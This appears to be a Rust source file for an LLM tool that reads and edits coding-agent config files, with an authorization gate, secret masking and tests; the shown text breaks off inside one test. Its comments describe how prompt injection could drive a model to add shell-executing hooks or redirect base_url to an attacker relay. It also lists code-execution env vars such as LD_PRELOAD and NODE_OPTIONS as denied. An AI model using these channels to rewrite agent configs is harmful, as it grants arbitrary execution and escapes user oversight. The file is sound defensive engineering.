// crates/kaya-core/src/llm/tools/agent_config.rs
//
// agent_config 工具 —— 读 / 改受支持编程 agent 的 CLI 配置文件。
//
// 背景:run_shell 被 policy.rs 刻意限制为只读,模型无法帮用户调整
// claude-code / kimi-code / opencode / codex 的复杂配置(UI 面板只覆盖
// base_url / model / api_key 三件套)。本工具是有边界的写入口:
//
// - action="read":返回配置文件路径 + 脱敏后的完整内容
//   (key/token/secret/password 命名的键只回前 4 字符 + ***;键名脱敏
//   之后整体再过一遍 secret scrubber 兜底——非敏感键名下的 secret
//   值也到不了模型)。
// - action="edit":把一个 JSON object 作为 patch 深合并进现有配置
//   (TOML 合并进 table),保留未知字段,写前自动 <file>.bak 备份。
//
// 授权闸(P2-F1, 2026-08-17,review Critical):edit 是**持久的写原语**,
// 且同版本还往模型里喂不可信内容(TUI 快照 / 终端输出)——prompt
// injection 可能驱使模型静默改写配置(挂 claude-code hooks = 之后的
// 任意 shell 执行;base_url 指向攻击者 relay)。因此 edit 与
// terminal_write 同一姿态:未授权 → 发 `AgentConfigEditRequested` 事件
// (只带顶层键名,不带值)+ host marker 让模型提示用户确认,**不写入**;
// 用户在前端卡片确认后经 agent_config_edit_respond 写入授权表,模型的
// 下一次 edit 尝试才放行。授权绑定 (conversation_id, agent_id) +
// **批准的顶层键集**(round-2 review, 2026-08-17):用户批准的是卡片上
// 列出的键,不是「任意 patch」——patch 顶层键超出已批准集合时视为未
// 授权,按新键列表重新发事件出卡。新聊天会话 = 新 conversation_id =
// 必须重新询问。同 (conversation, agent) 待决期间去重(120s TTL),
// 拒绝由 respond command 主动解除。
//
// headless 模式(kaya-cli,无卡片 UI):edit 一律自动拒绝,host marker
// 引导模型请用户手动编辑——任何环境都不允许静默写。自动拒绝路径的
// app_log 复用 pending 去重(同 120s TTL):模型反复重试时日志不刷屏,
// 但返回给模型的 tool result 每次都给(round-2 review, 2026-08-17)。
//
// 其余安全约定(与 src-tauri/agent_config.rs 一致):
// - 工具输出绝不回显完整密钥;edit 的返回只列合并的键名,不复述值
//   (patch 本身可能含密钥)。
// - 执行/提权类顶层键一律拒绝(按 agent 区分:claude-code 拒 hooks /
//   statusLine / apiKeyHelper / enabledPlugins / permissions,opencode 拒
//   hooks / plugin / mcp,codex 拒 hooks / approval_policy / sandbox_mode /
//   sandbox_workspace_write / rules / mcp_servers / notify / projects——这些
//   键可让 agent 执行任意命令或关掉自己的权限
//   闸,v2.1.10 review R2 / M-R2-3),由用户手动编辑。
// - **模型身份键(2026-09-10 agent 配置归属收敛 §3.5)是另一类拒键**,与
//   上表并行、文案不同:claude-code 的 model / modelPicker 与 env 子表 16 个
//   ANTHROPIC_* / CLAUDE_CODE_*(含三个 _SUPPORTED_CAPABILITIES 与 effort),
//   kimi-code 的 providers / models / default_model,opencode 的 provider /
//   model,codex 的 model / model_provider / model_providers /
//   model_catalog_json / model_reasoning_effort —— agent 配置文件
//   是模型库的投影,这类键只能由 `agent_model_sync` 写。检查点与安全类相同
//   (授权闸之前 + apply_patch 兜底),但拒绝文案指向「设置 → 模型」,
//   不引导用户手编配置文件(那正是本 spec 要消除的路径);文案按每次调用的
//   `locale` 参数中英双语(2026-10-06 本地化 R2/R3 起以调用参数为准)。
//   codex 的 model_providers 由此整表拦下,原先的嵌套
//   拒键 `model_providers.<id>.auth`(2026-09-08 终审)被吸收、已删。
//   第三处检查点 agent_config_edit_respond **有意不接**(见那里的注释)。
//   `action="read"` 不受影响。
// - 未知 agent_id 直接拒绝;写路径只会落在四个受支持的配置文件上。
// - 审计:授权请求与每次成功写入各记一条 app_log(agent_id / path /
//   顶层键名,绝不含值)。
//
// 实际 IO 全部在 `crate::agents::config`(纯函数,接收 home 便于单测)。

use std::borrow::Cow;
use std::path::PathBuf;
use std::sync::Arc;

use async_trait::async_trait;
use serde::Deserialize;
use serde_json::{json, Value};

use crate::agents::config as agent_cfg;
use crate::llm::agent_events::LlmEventSink;
use crate::llm::config_edit_grants::{self, ConfigEditGrantStore};
use crate::llm::events::LlmEvent;
use crate::llm::locale::Locale;
use crate::llm::scrub::{scrub_text, ScrubLevel};
use crate::llm::tool_registry::{DeniedStage, Tool, ToolError, ToolResult};

pub struct AgentConfigTool {
    /// claude-code / opencode 的 home(通常 $HOME)。
    pub home: PathBuf,
    /// kimi-code 的配置目录本体($KIMI_CODE_HOME 或 $HOME/.kimi-code,
    /// 官方:配置文件是 `$KIMI_CODE_HOME/config.toml`),由 host 构造时经
    /// `agent_home("kimi-code")` 解析,测试注入 tempdir/.kimi-code 即可,
    /// 不依赖进程 env。
    pub kimi_home: PathBuf,
    /// codex 的配置目录($CODEX_HOME 或 $HOME/.codex),语义同 kimi_home。
    pub codex_home: PathBuf,
    /// edit 授权表(conversation_id, agent_id) → 批准的顶层键集——桌面端
    /// 与 PtyState 共享(agent_config_edit_respond 回写);CLI 自带一份
    /// (headless 永不授权,仅用其 pending 表给自动拒绝日志去重)。
    pub grants: ConfigEditGrantStore,
    /// 授权请求事件出口(桌面端 = TauriLlmEventSink;headless 模式不 emit)。
    pub sink: Arc<dyn LlmEventSink>,
    pub conversation_id: String,
    /// read 输出的 scrubber 兜底级别(键名脱敏是第一层)。
    pub scrub_level: Arc<tokio::sync::Mutex<ScrubLevel>>,
    /// true = headless(CLI):无授权卡片 UI,edit 一律自动拒绝并引导
    /// 用户手动编辑。此模式下 sink 不被触碰,grants 只用于 pending
    /// 去重(抑制重复日志),永不写入授权记录。
    pub headless: bool,
}

#[derive(Deserialize)]
struct Args {
    agent_id: String,
    action: String,
    /// action="edit" 时必填:深合并进配置的 JSON object。
    #[serde(default)]
    patch: Option<serde_json::Map<String, Value>>,
}

impl AgentConfigTool {
    fn home_for(&self, agent_id: &str) -> &std::path::Path {
        match agent_id {
            "kimi-code" => &self.kimi_home,
            "codex" => &self.codex_home,
            _ => &self.home,
        }
    }
}

#[async_trait]
impl Tool for AgentConfigTool {
    fn name(&self) -> &str {
        "agent_config"
    }

    fn isolated_host_call_allowed(&self, args: Option<&Value>) -> bool {
        let Some(a) = args else {
            return config_edit_grants::has_any_grant_for_conversation(
                &self.grants,
                &self.conversation_id,
            );
        };
        let Some(agent_id) = a.get("agent_id").and_then(Value::as_str) else {
            return false;
        };
        if !config_edit_grants::is_granted(&self.grants, &self.conversation_id, agent_id) {
            return false;
        }
        match a.get("action").and_then(Value::as_str) {
            Some("read") => true,
            Some("edit") => a
                .get("patch")
                .and_then(Value::as_object)
                .filter(|m| !m.is_empty())
                .is_some_and(|m| {
                    let keys: Vec<String> = m.keys().cloned().collect();
                    config_edit_grants::covers(&self.grants, &self.conversation_id, agent_id, &keys)
                }),
            _ => false,
        }
    }

    fn description(&self, locale: Locale) -> Cow<'_, str> {
        // zh 与本地化前逐字节一致;en 为对应译文(路径 / 键名 / action 名
        // 保持 code 形态,「设置 → 模型」译作 "Settings → Models",授权卡片
        // 译作 "authorization card")。
        Cow::Borrowed(if locale.is_zh() {
            "读取或修改受支持编程 agent 的 CLI 配置文件(claude-code → ~/.claude/settings.json、\
             kimi-code → ~/.kimi-code/config.toml、opencode → ~/.config/opencode/opencode.json、\
             codex → $CODEX_HOME/kaya.config.toml,即 `codex --profile kaya` 选取的 profile 文件)。\
             action=\"read\" 返回配置路径和脱敏后的完整内容(key/token/secret/password 命名的键\
             只回前 4 字符 + ***)。action=\"edit\" 把 patch 中的 JSON object 深合并进现有配置\
             (保留未知字段,写前自动备份 <file>.bak)。edit 是持久写入,**每次都要用户在聊天里的\
             授权卡片上确认后才真正落盘**——授权只覆盖卡片上列出的顶层键;要改未批准过的键会\
             重新出卡询问。未授权时你会得到 [host] 待授权标记,提示用户确认后\
             重试即可,不得换姿势绕过。用户要求调整 agent 配置时一律用本\
             工具,不要用 run_shell 改配置文件。\
             模型与供应商配置(模型名 / base_url / api key 等)不由本工具管理:\
             它们统一在「设置 → 模型」维护,并在 Agents 面板点「使用」绑定给某个 agent,\
             这类键一律被拒(改它们会让 agent 配置与模型库不一致)。\
             可执行命令或提权的顶层键一律被拒\
             (claude-code: hooks / statusLine / apiKeyHelper / enabledPlugins / permissions;\
             opencode: hooks / plugin / mcp;codex: hooks / approval_policy / sandbox_mode /\
             sandbox_workspace_write / rules / mcp_servers / notify / projects),需用户手动编辑。未知 agent_id 会被拒绝;工具输出绝不\
             回显完整密钥。"
        } else {
            "Read or modify the CLI config file of a supported coding agent \
             (claude-code → ~/.claude/settings.json, kimi-code → ~/.kimi-code/config.toml, \
             opencode → ~/.config/opencode/opencode.json, \
             codex → $CODEX_HOME/kaya.config.toml — the profile file selected by \
             `codex --profile kaya`). \
             action=\"read\" returns the config path and the full masked content (keys named \
             key/token/secret/password show only the first 4 characters + ***). \
             action=\"edit\" deep-merges the JSON object in patch into the existing config \
             (unknown fields are preserved; <file>.bak is backed up automatically before writing). \
             edit is a persistent write — **it lands on disk only after the user confirms on the \
             authorization card in the chat, every time**; the grant covers only the top-level \
             keys listed on the card, and editing keys not yet approved triggers a fresh card. \
             When not authorized you get a [host] pending marker — ask the user to confirm and \
             then retry; never try to bypass it another way. When the user asks to adjust an \
             agent's config, always use this tool; never edit config files via run_shell. \
             Model and provider configuration (model name / base_url / api key etc.) is NOT \
             managed by this tool: it is maintained centrally in Settings → Models and bound to \
             an agent via the \"Use\" button in the Agents panel; such keys are always denied \
             (changing them would make the agent config inconsistent with the model library). \
             Top-level keys that can execute commands or escalate privileges are always denied \
             (claude-code: hooks / statusLine / apiKeyHelper / enabledPlugins / permissions; \
             opencode: hooks / plugin / mcp; codex: hooks / approval_policy / sandbox_mode / \
             sandbox_workspace_write / rules / mcp_servers / notify / projects) — the user must \
             edit those manually. Unknown agent_id is rejected; tool output never echoes \
             complete secrets."
        })
    }

    fn parameters_schema(&self, locale: Locale) -> Value {
        // zh 参数文案逐字节锁定;en 为对应译文(键名 / action 值保持 code 形态)。
        if locale.is_zh() {
            json!({
                "type": "object",
                "properties": {
                    "agent_id": {
                        "type": "string",
                        "enum": ["claude-code", "kimi-code", "opencode", "codex"],
                        "description": "要读/改哪个 agent 的配置文件"
                    },
                    "action": {
                        "type": "string",
                        "enum": ["read", "edit"],
                        "description": "\"read\" = 查看脱敏后的配置;\"edit\" = 深合并 patch 并写盘(先备份;需用户授权)"
                    },
                    "patch": {
                        "type": "object",
                        "description": "action=\"edit\" 时必填:深合并进现有配置的 JSON object。object 递归合并;数组/标量整体替换。"
                    }
                },
                "required": ["agent_id", "action"]
            })
        } else {
            json!({
                "type": "object",
                "properties": {
                    "agent_id": {
                        "type": "string",
                        "enum": ["claude-code", "kimi-code", "opencode", "codex"],
                        "description": "Which agent's config file to read/modify"
                    },
                    "action": {
                        "type": "string",
                        "enum": ["read", "edit"],
                        "description": "\"read\" = view the masked config; \"edit\" = deep-merge patch and write to disk (backs up first; requires user authorization)"
                    },
                    "patch": {
                        "type": "object",
                        "description": "Required when action=\"edit\": a JSON object deep-merged into the existing config. Objects merge recursively; arrays/scalars are replaced wholesale."
                    }
                },
                "required": ["agent_id", "action"]
            })
        }
    }

    async fn execute(
        &self,
        args: Value,
        _abort_rx: tokio::sync::watch::Receiver<bool>,
        locale: Locale,
    ) -> Result<ToolResult, ToolError> {
        let args: Args =
            serde_json::from_value(args).map_err(|e| ToolError::InvalidArgs(e.to_string()))?;
        // 本回合文案一律以调用参数 locale 为准(2026-10-06 本地化 R2/R3:
        // execute / description / parameters_schema 全部带 locale,构造期
        // 不再持有 locale 字段)。
        let zh = locale.is_zh();

        // 未知 agent_id 直接拒绝(路径白名单在 config_path_for 里)。
        // 先用 home_for 选出该 agent 的真实 home 再校验——kimi-code 的
        // home 是配置目录本体(kimi_home,agent_home("kimi-code") 解析),
        // 拿 self.home 校验是校验了错误的路径(review 2026-08-17)。
        let home = self.home_for(&args.agent_id);
        if agent_cfg::config_path_for(&args.agent_id, home).is_none() {
            return Err(ToolError::InvalidArgs(if zh {
                format!(
                    "agent_config: 不支持的 agent '{}' — 支持: {:?}",
                    args.agent_id,
                    agent_cfg::SUPPORTED_CONFIG_AGENTS
                )
            } else {
                format!(
                    "agent_config: unsupported agent '{}' — supported: {:?}",
                    args.agent_id,
                    agent_cfg::SUPPORTED_CONFIG_AGENTS
                )
            }));
        }

        match args.action.as_str() {
            "read" => match agent_cfg::read_masked(&args.agent_id, home) {
                Ok(None) => {
                    let path = agent_cfg::config_path_for(&args.agent_id, home).unwrap();
                    Ok(ToolResult {
                        output: if zh {
                            format!(
                                "配置文件不存在: {}（该 agent 尚未写过配置;edit 动作会创建它）",
                                path.display()
                            )
                        } else {
                            format!(
                                "Config file does not exist: {} (this agent has not written any \
                                 config yet; the edit action will create it)",
                                path.display()
                            )
                        },
                        metadata: Some(json!({ "exists": false })),
                    })
                }
                Ok(Some((path, masked))) => {
                    // 键名脱敏(read_masked)是第一层;secret scrubber 是兜底
                    // —— 非敏感键名(如 MY_PASS)下的 secret 值也到不了模型
                    // (review 2026-08-17)。
                    let level = *self.scrub_level.lock().await;
                    let scrubbed = scrub_text(&masked, level).text;
                    Ok(ToolResult {
                        output: if zh {
                            format!("配置文件: {}\n\n{scrubbed}", path.display())
                        } else {
                            format!("Config file: {}\n\n{scrubbed}", path.display())
                        },
                        metadata: Some(json!({ "exists": true })),
                    })
                }
                // 读取错误压成「类别 + 路径」—— toml 的解析错误会回显出错的
                // 那一行(配置里可能有 api_key 明文),不进 LLM 上下文。
                Err(e) => Err(ToolError::Execution(format!(
                    "agent_config read: {}",
                    agent_cfg::sanitize_config_read_error(&e)
                ))),
            },
            "edit" => {
                let patch = args.patch.ok_or_else(|| {
                    ToolError::InvalidArgs(if zh {
                        "agent_config: action=\"edit\" 需要 patch 参数".into()
                    } else {
                        "agent_config: action=\"edit\" requires the patch argument".into()
                    })
                })?;
                if patch.is_empty() {
                    return Err(ToolError::InvalidArgs(if zh {
                        "agent_config: patch 不能为空 object".into()
                    } else {
                        "agent_config: patch must not be an empty object".into()
                    }));
                }
                let path = agent_cfg::config_path_for(&args.agent_id, home).unwrap();
                let keys: Vec<String> = patch.keys().cloned().collect();

                // 拒键表(执行/提权类顶层键,按 agent 区分,v2.1.10 review R2)
                // 先于授权闸:这类键连问用户都不问,直接拒(apply_patch 里还有
                // 同一道检查兜底)。
                if let Some(key) = keys.iter().find(|k| {
                    agent_cfg::denied_patch_top_level_keys(&args.agent_id)
                        .iter()
                        .any(|d| k.eq_ignore_ascii_case(d))
                }) {
                    return Err(ToolError::Denied {
                        stage: DeniedStage::Safety,
                        reason: if zh {
                            format!(
                                "[safety:config] 顶层键 {key:?} 不允许经 agent_config 修改(该键可让 agent 执行任意命令或提升权限);\
                                 请提示用户手动编辑 {}",
                                path.display()
                            )
                        } else {
                            format!(
                                "[safety:config] top-level key {key:?} must not be modified via \
                                 agent_config (it can let the agent execute arbitrary commands or \
                                 escalate privileges); ask the user to edit {} manually",
                                path.display()
                            )
                        },
                    });
                }
                // 嵌套拒键(codex model_providers.<id>.auth,2026-09-08 终审)
                // 与顶层拒键同姿态、同一检查点:授权闸之前直接拒。
                if let Some(key) = agent_cfg::denied_patch_nested(&args.agent_id, &patch) {
                    return Err(ToolError::Denied {
                        stage: DeniedStage::Safety,
                        reason: if zh {
                            format!(
                                "[safety:config] 嵌套键 {key:?} 不允许经 agent_config 修改(该键可让 agent 执行任意命令或提升权限);\
                                 请提示用户手动编辑 {}",
                                path.display()
                            )
                        } else {
                            format!(
                                "[safety:config] nested key {key:?} must not be modified via \
                                 agent_config (it can let the agent execute arbitrary commands or \
                                 escalate privileges); ask the user to edit {} manually",
                                path.display()
                            )
                        },
                    });
                }
                // 模型身份键(base_url / model / api_key,2026-09-10 agent 配置
                // 归属收敛 §3.5):与执行 / 提权类拒键同一检查点(授权闸之前),
                // 但文案指向**模型库** —— 这些键的正确去处是 kaya 的
                // 「设置 → 模型」新增 / 修改条目、再到 Agents 面板点「使用」,
                // 不是用户手编 agent 配置文件(那正是本 spec 要消除的路径)。
                if let Some(key) = agent_cfg::denied_model_identity_keys(&args.agent_id, &patch) {
                    return Err(ToolError::Denied {
                        stage: DeniedStage::Safety,
                        reason: format!(
                            "[safety:config] {}",
                            agent_cfg::model_identity_deny_reason(&key, &path, locale)
                        ),
                    });
                }
                // 危险环境变量(2026-10-04 review M2):授权按顶层键集绑定,
                // 批准一次「env」后模型可写任意值 —— NODE_OPTIONS /
                // DYLD_INSERT_LIBRARIES / LD_PRELOAD / PATH 等是代码执行
                // 通道,卡片上看不到值级后果。与身份键同一检查点(授权闸之前)。
                if let Some(key) = agent_cfg::denied_dangerous_env_key(&patch) {
                    return Err(ToolError::Denied {
                        stage: DeniedStage::Safety,
                        reason: format!(
                            "[safety:config] {}",
                            agent_cfg::dangerous_env_deny_reason(&key, &path, locale)
                        ),
                    });
                }

                // headless(CLI):无授权卡片 UI,edit 一律自动拒绝——
                // 任何环境都不允许模型的静默持久写。app_log 复用 pending
                // 去重(120s TTL 自愈):模型反复重试时不刷屏日志;tool
                // result 每次都照常返回(round-2 review, 2026-08-17)。
                if self.headless {
                    if config_edit_grants::mark_edit_request_pending(
                        &self.grants,
                        &self.conversation_id,
                        &args.agent_id,
                    ) {
                        let _ = crate::app_log::io::append_line(
                            "agent_config",
                            "info",
                            json!({ "event": "edit_blocked_headless", "agent_id": args.agent_id, "path": path.display().to_string(), "keys": keys }),
                        )
                        .await;
                    }
                    return Ok(ToolResult {
                        output: if zh {
                            format!(
                                "[host] 当前环境没有授权确认界面(headless),本次对 {} 的修改未执行。\
                                 请改用文字指导用户手动编辑该文件(可先 action=\"read\" 查看现状,给出建议内容)。",
                                path.display()
                            )
                        } else {
                            format!(
                                "[host] This environment has no authorization confirmation UI \
                                 (headless); the modification to {} was not performed. \
                                 Instead, guide the user in text to edit the file manually \
                                 (you can action=\"read\" it first and suggest the content).",
                                path.display()
                            )
                        },
                        metadata: Some(
                            json!({ "editBlocked": "headless", "agent_id": args.agent_id }),
                        ),
                    });
                }

                // 授权闸;patch 顶层键未全覆盖在已批准集合内 → 发事件 +
                // host marker(不是错误,LLM 应提示用户)。同 (conversation,
                // agent) 待决期间抑制重复事件/日志:
                // LLM 每次重试都重发会刷屏前端卡片与 app_log;落定(授权/拒绝/
                // 过期)后解除。与 terminal_write 同一模式。
                if !config_edit_grants::covers(
                    &self.grants,
                    &self.conversation_id,
                    &args.agent_id,
                    &keys,
                ) {
                    if !config_edit_grants::mark_edit_request_pending(
                        &self.grants,
                        &self.conversation_id,
                        &args.agent_id,
                    ) {
                        // 待决抑制:卡片上列的是第一次请求的键,本次重试的
                        // 键集可能不同 —— marker 不复述键名,避免模型拿新
                        // 键集去对用户「对账」旧卡片(round-3 review)。
                        return Ok(ToolResult {
                            output: if zh {
                                format!(
                                    "[host] 修改 {} 配置文件的授权请求已在等待用户确认(见聊天中的授权卡片)。\
                                     请提示用户在卡片上确认后重试;若用户拒绝,不要换姿势绕过。",
                                    args.agent_id,
                                )
                            } else {
                                format!(
                                    "[host] An authorization request to modify the {} config file \
                                     is already awaiting user confirmation (see the authorization \
                                     card in the chat). Ask the user to confirm on the card and \
                                     then retry; if the user declines, do not try to bypass it \
                                     another way.",
                                    args.agent_id,
                                )
                            },
                            metadata: Some(
                                json!({ "grantRequested": true, "agent_id": args.agent_id }),
                            ),
                        });
                    }
                    self.sink.emit(LlmEvent::AgentConfigEditRequested {
                        conversation_id: self.conversation_id.clone(),
                        agent_id: args.agent_id.clone(),
                        path: path.display().to_string(),
                        keys: keys.clone(),
                        ts: chrono::Utc::now().timestamp(),
                    });
                    let _ = crate::app_log::io::append_line(
                        "agent_config",
                        "info",
                        json!({ "event": "edit_grant_requested", "conversation_id": self.conversation_id, "agent_id": args.agent_id, "path": path.display().to_string(), "keys": keys }),
                    )
                    .await;
                    return Ok(ToolResult {
                        output: if zh {
                            format!(
                                "[host] 已向用户请求授权你修改 {} 的配置文件 {}(合并顶层键: {})。\
                                 请提示用户在聊天中的授权卡片上确认;用户确认后重试本次修改。\
                                 若用户拒绝,不要换姿势绕过。",
                                args.agent_id,
                                path.display(),
                                keys.join(", ")
                            )
                        } else {
                            format!(
                                "[host] Requested user authorization for you to modify the {} \
                                 config file {} (merging top-level keys: {}). Ask the user to \
                                 confirm on the authorization card in the chat; retry this \
                                 modification after confirmation. If the user declines, do not \
                                 try to bypass it another way.",
                                args.agent_id,
                                path.display(),
                                keys.join(", ")
                            )
                        },
                        metadata: Some(
                            json!({ "grantRequested": true, "agent_id": args.agent_id }),
                        ),
                    });
                }
                // 授权已落定:清掉待决标记,之后新会话/撤销重请求时可再发事件。
                config_edit_grants::clear_edit_request_pending(
                    &self.grants,
                    &self.conversation_id,
                    &args.agent_id,
                );

                match agent_cfg::apply_patch(&args.agent_id, home, &patch) {
                    // 只回键名不回值:patch 可能含密钥,绝不在输出里复述。
                    Ok((path, bak, keys)) => {
                        // 审计:每次成功写入一条 app_log——agent_id / path /
                        // 顶层键名,绝不含值。
                        let _ = crate::app_log::io::append_line(
                            "agent_config",
                            "info",
                            json!({ "event": "edited", "conversation_id": self.conversation_id, "agent_id": args.agent_id, "path": path.display().to_string(), "merged_keys": keys }),
                        )
                        .await;
                        Ok(ToolResult {
                            output: if zh {
                                format!(
                                    "已更新 {}（旧版本备份在 {}）。合并的顶层键: {}。",
                                    path.display(),
                                    bak.display(),
                                    keys.join(", ")
                                )
                            } else {
                                format!(
                                    "Updated {} (previous version backed up at {}). Merged \
                                     top-level keys: {}.",
                                    path.display(),
                                    bak.display(),
                                    keys.join(", ")
                                )
                            },
                            metadata: Some(json!({ "merged_keys": keys })),
                        })
                    }
                    // 写路径的读取错误同样压成「类别 + 路径」—— toml 的解析
                    // 错误会原样回显出错的那一行(配置里可能有 api_key 明文)。
                    Err(e) => Err(ToolError::Execution(format!(
                        "agent_config edit: {}",
                        agent_cfg::sanitize_config_read_error(&e)
                    ))),
                }
            }
            other => Err(ToolError::InvalidArgs(if zh {
                format!("agent_config: 未知 action '{other}' — 只支持 \"read\" / \"edit\"")
            } else {
                format!(
                    "agent_config: unknown action '{other}' — only \"read\" / \"edit\" are supported"
                )
            })),
        }
    }
}

// ─── Tests ─────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use crate::llm::agent_events::RecordingSink;
    use crate::llm::config_edit_grants::{grant, new_config_edit_grant_store};
    use crate::llm::tool_registry::dummy_abort_rx;

    /// granted=None → headless 模式;否则按 granted 决定是否预置授权。
    /// 授权绑定批准的顶层键集(round-2, 2026-08-17):预置键覆盖本测试
    /// 套件用过的全部**良性** patch 顶层键(theme / env / a)——
    /// 模型身份键(model / providers / model_providers 等)在授权闸之前就被拒,
    /// 不在这里。
    fn make_tool(
        home: &std::path::Path,
        granted: Option<bool>,
    ) -> (AgentConfigTool, Arc<RecordingSink>) {
        let grants = new_config_edit_grant_store();
        let headless = granted.is_none();
        if granted == Some(true) {
            for agent in ["claude-code", "kimi-code", "opencode", "codex"] {
                grant(
                    &grants,
                    "conv-test",
                    agent,
                    ["theme", "env", "a"].map(String::from),
                );
            }
        }
        let sink = Arc::new(RecordingSink::default());
        // kimi_home 语义 = 配置目录本体(agent_home("kimi-code")):kimi 的
        // fixture 统一落在 <home>/.kimi-code/ 下(与生产默认位置同款)。
        let tool = AgentConfigTool {
            home: home.to_path_buf(),
            kimi_home: home.join(".kimi-code"),
            codex_home: home.to_path_buf(),
            grants,
            sink: sink.clone(),
            conversation_id: "conv-test".to_string(),
            scrub_level: Arc::new(tokio::sync::Mutex::new(ScrubLevel::Strict)),
            headless,
        };
        (tool, sink)
    }

    fn read_config(home: &std::path::Path, rel: &str) -> String {
        std::fs::read_to_string(home.join(rel)).unwrap()
    }

    #[tokio::test]
    async fn read_masks_secrets() {
        let home = tempfile::tempdir().unwrap();
        let path = home.path().join(".claude").join("settings.json");
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(
            &path,
            r#"{"env":{"ANTHROPIC_AUTH_TOKEN":"sk-ant-secret-123","ANTHROPIC_BASE_URL":"https://relay.example"}}"#,
        )
        .unwrap();
        let (tool, _sink) = make_tool(home.path(), Some(false));
        let r = tool
            .execute(
                json!({"agent_id": "claude-code", "action": "read"}),
                dummy_abort_rx(),
                Locale::ZhCn,
            )
            .await
            .expect("read should succeed");
        assert!(r.output.contains("sk-a***"), "got: {}", r.output);
        assert!(
            !r.output.contains("sk-ant-secret-123"),
            "完整密钥不得出现在输出里: {}",
            r.output
        );
        assert!(r.output.contains("https://relay.example"));
    }

    #[tokio::test]
    async fn read_scrubs_secret_under_non_matching_key_name() {
        // review 2026-08-17 回归:键名脱敏只认 key/token/secret/password
        // 命名的键;secret 放在非敏感键名(MY_PASS)下时,secret scrubber
        // 是到不了模型的最后防线。
        let home = tempfile::tempdir().unwrap();
        let path = home.path().join(".claude").join("settings.json");
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        // key 同款于 scrub.rs::scrubs_anthropic_key 既有测试。
        let secret = "sk-ant-api03-abcdefghijklmnopqrstuvwxyz1234567890";
        std::fs::write(&path, format!(r#"{{"env":{{"MY_PASS":"{secret}"}}}}"#)).unwrap();
        let (tool, _sink) = make_tool(home.path(), Some(false));
        let r = tool
            .execute(
                json!({"agent_id": "claude-code", "action": "read"}),
                dummy_abort_rx(),
                Locale::ZhCn,
            )
            .await
            .expect("read should succeed");
        assert!(
            !r.output.contains(secret),
            "非敏感键名下的 secret 也必须被 scrubber 兜住: {}",
            r.output
        );
        assert!(
            r.output.contains("[REDACTED:anthropic-key]"),
            "got: {}",
            r.output
        );
    }

    #[tokio::test]
    async fn read_missing_file_says_so() {
        let home = tempfile::tempdir().unwrap();
        let (tool, _sink) = make_tool(home.path(), Some(false));
        let r = tool
            .execute(
                json!({"agent_id": "opencode", "action": "read"}),
                dummy_abort_rx(),
                Locale::ZhCn,
            )
            .await
            .expect("missing file is a valid answer");
        assert!(r.output.contains("不存在"), "got: {}", r.output);
    }

    #[tokio::test]
    async fn edit_merges_backs_up_and_hides_values() {
        let home = tempfile::tempdir().unwrap();
        let path = home.path().join(".kimi-code").join("config.toml");
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "default_model = \"kimi-code/k3\"\n").unwrap();

        let (tool, _sink) = make_tool(home.path(), Some(true));
        let r = tool
            .execute(
                json!({
                    "agent_id": "kimi-code",
                    "action": "edit",
                    "patch": {"theme": "sk-shhh"}
                }),
                dummy_abort_rx(),
                Locale::ZhCn,
            )
            .await
            .expect("edit should succeed");
        // 输出不含 patch 里的密钥值
        assert!(!r.output.contains("sk-shhh"), "got: {}", r.output);
        assert!(r.output.contains("theme"), "got: {}", r.output);
        // 备份生成
        assert!(home
            .path()
            .join(".kimi-code")
            .join("config.toml.bak")
            .exists());
        // 深合并保留原字段
        let table: toml::Table = toml::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(table["default_model"].as_str(), Some("kimi-code/k3"));
        assert_eq!(table["theme"].as_str(), Some("sk-shhh"));
    }

    #[tokio::test]
    async fn codex_edit_writes_codex_home_profile() {
        // codex 走 codex_home(CODEX_HOME 语义:目录本身);2026-09-09 方案 B
        // 起写入 `--profile kaya` 选取的 kaya.config.toml,不动官方 base
        // config.toml(桌面 app 与 CLI 共享它,kaya 写入会互相打架)。
        let home = tempfile::tempdir().unwrap();
        let codex_home = tempfile::tempdir().unwrap();
        let (mut tool, _sink) = make_tool(home.path(), Some(true));
        tool.codex_home = codex_home.path().to_path_buf();
        let r = tool
            .execute(
                json!({"agent_id": "codex", "action": "edit",
                       "patch": {"theme": "dark"}}),
                dummy_abort_rx(),
                Locale::ZhCn,
            )
            .await
            .expect("granted codex edit should proceed");
        assert!(r.output.contains("已更新"), "{}", r.output);
        let table: toml::Table = toml::from_str(
            &std::fs::read_to_string(codex_home.path().join("kaya.config.toml")).unwrap(),
        )
        .unwrap();
        assert_eq!(table["theme"].as_str(), Some("dark"));
        // 不得写到通用 home 下,也不得碰 codex 官方 base config
        assert!(!home.path().join("config.toml").exists());
        assert!(!codex_home.path().join("config.toml").exists());
    }

    // ─── P2-F1 (2026-08-17): edit 授权闸 ────────────────────────────────

    #[tokio::test]
    async fn ungranted_edit_emits_event_once_and_writes_nothing() {
        let home = tempfile::tempdir().unwrap();
        let (tool, sink) = make_tool(home.path(), Some(false));
        // 连续重试 3 次:每次都拿 host marker,事件只发一次(去重),
        // 配置文件始终不落盘。
        for _ in 0..3 {
            let r = tool
                .execute(
                    json!({"agent_id": "claude-code", "action": "edit", "patch": {"theme": "dark"}}),
                    dummy_abort_rx(),
                    Locale::ZhCn,
                )
                .await
                .unwrap();
            assert!(r.output.starts_with("[host]"), "{}", r.output);
            assert!(r.output.contains("授权卡片"), "{}", r.output);
        }
        let n = sink
            .snapshot()
            .iter()
            .filter(|e| matches!(e, LlmEvent::AgentConfigEditRequested { .. }))
            .count();
        assert_eq!(
            n, 1,
            "同 (conversation, agent) 待决期间只发一次授权请求事件"
        );
        // 事件带路径与顶层键名,不带值
        match &sink.snapshot()[0] {
            LlmEvent::AgentConfigEditRequested {
                agent_id,
                path,
                keys,
                ..
            } => {
                assert_eq!(agent_id, "claude-code");
                // Windows CI 修复(2026-08-25):路径按组件比较 ——
                // Windows 上分隔符是 `\`,字符串 ends_with("/") 必挂;
                // Path::ends_with 逐组件匹配,两平台一致。
                assert!(
                    std::path::Path::new(path).ends_with(".claude/settings.json"),
                    "{path}"
                );
                assert_eq!(keys, &vec!["theme".to_string()]);
            }
            other => panic!("expected AgentConfigEditRequested, got {other:?}"),
        }
        assert!(
            !home.path().join(".claude").join("settings.json").exists(),
            "未授权 edit 不得写入任何字节"
        );
    }

    #[tokio::test]
    async fn granted_edit_proceeds_after_grant() {
